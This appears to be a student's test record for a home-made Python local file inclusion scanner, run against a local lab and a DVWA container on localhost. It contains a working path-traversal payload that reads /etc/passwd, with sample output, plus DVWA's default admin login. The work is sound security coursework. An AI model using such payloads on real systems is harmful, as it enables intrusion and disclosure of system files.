# Test Record

## Course Requirement Mapping

- Language: Python.
- Programming style: procedural functions are used for crawling, parsing,
  request building, evidence detection, and output.
- Scan scope: links and form submission targets on the given URL.
- Result display: vulnerable links/forms are printed with parameter, payload,
  evidence type, and response snippet.
- Framework restriction: no vulnerability scanning framework is used.

## Functional Modules

```mermaid
flowchart TD
    A[Input target URL] --> B[HTTP request module]
    B --> C[HTML link and form parser]
    C --> D[Candidate parameter extractor]
    D --> E[Payload injection module]
    E --> F[Evidence detection module]
    F --> G[Result output module]
```

## Program Flow

```mermaid
flowchart TD
    A[Start] --> B[Read target, depth, cookie/login options]
    B --> C[Optional DVWA login and security setup]
    C --> D[Crawl target page]
    D --> E[Collect links and forms]
    E --> F[Inject payload into each testable parameter]
    F --> G[Send GET or POST request]
    G --> H{Sensitive file evidence found?}
    H -- Yes --> I[Record vulnerable link/form]
    H -- No --> J[Continue next payload]
    I --> K[Print scan report]
    J --> K
    K --> L[End]
```

## Local Lab Test

Start lab:

```powershell
python .\local_lfi_lab.py --host 127.0.0.1 --port 8090
```

Run scanner:

```powershell
python .\lfi_scanner.py http://127.0.0.1:8090/ --max-depth 1
```

Expected findings:

- `GET /view?file=...`, parameter `file`, evidence `custom_marker`.
- `POST /post-view`, parameter `template`, evidence `custom_marker`.
- `/safe?file=...` should not be reported.

## DVWA Test

Environment:

- Date: 2026-06-02.
- DVWA URL: `http://127.0.0.1:4280/`.
- Docker services: `dvwa-dvwa-1`, `dvwa-db-1`.
- Database: initialized successfully from `setup.php`.
- Login account: `admin/password`.
- Security level: `low`.

Command:

```powershell
python .\lfi_scanner.py "http://127.0.0.1:4280/vulnerabilities/fi/?page=include.php" --dvwa-login --dvwa-security low
```

Actual result:

- Candidates: 1.
- Test requests: 4.
- Findings: 1.
- Vulnerable URL:
  `http://127.0.0.1:4280/vulnerabilities/fi/?page=../../../../../../etc/passwd`
- Vulnerable parameter: `page`.
- Payload: `../../../../../../etc/passwd`.
- Evidence: `unix_passwd`.
- Evidence snippet includes:

```text
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
```

JSON evidence file:

```text
D:\tmp\file_include_scanner\dvwa_scan_results.json
```
